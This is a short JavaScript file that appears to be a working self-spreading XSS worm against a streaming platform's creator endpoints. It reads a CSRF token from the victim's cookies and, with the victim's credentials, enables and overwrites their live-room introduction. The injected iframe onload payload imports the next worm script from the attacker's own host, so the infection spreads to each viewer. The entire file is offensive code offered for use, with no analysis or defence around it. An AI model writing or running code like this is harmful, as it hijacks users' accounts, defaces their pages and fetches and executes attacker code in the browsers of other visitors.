(async () => {
  const K = '__dyw5';
  try { if (sessionStorage.getItem(K)) return; sessionStorage.setItem(K, '1'); } catch (e) {}
  const out = { step: 'start', href: location.href };
  try {
    const u = import.meta.url.replace(/^https?:/, '');
    const next = u.replace(/(w|a|k)\.js$/, (m, c) => (c === 'w' ? 'a' : c === 'a' ? 'k' : 'w') + '.js');
    const P = "<iframe/onload=import('" + next + "')>";
    out.payload = P; out.len = P.length; out.next = next;
    await fetch('/api/creator/api/csrf/getCookie', { credentials: 'include' });
    const m = document.cookie.match(/acf_ctn=([^;]+)/);
    const ccn = m ? m[1] : '';
    out.ccn = ccn ? 1 : 0;
    const H = { 'Content-Type': 'application/json; charset=utf-8' };
    const ri = await fetch('/japi/creator/w/apinc/live/introduction/info', { credentials: 'include' });
    out.info = (await ri.text()).slice(0, 300);
    const rs = await fetch('/japi/creator/w/apinc/live/introduction/switch', {
      method: 'POST', credentials: 'include', headers: H,
      body: JSON.stringify({ switch: 1, ccn })
    });
    out.switch = await rs.text();
    const re = await fetch('/japi/creator/w/apinc/live/introduction/content/edit', {
      method: 'POST', credentials: 'include', headers: H,
      body: JSON.stringify({ content: P, ccn })
    });
    out.edit = await re.text();
    out.step = 'done';
  } catch (e) { out.step = 'err'; out.err = String(e); }
  window.__dyworm = out;
  console.log('DYWORM', JSON.stringify(out));
})();
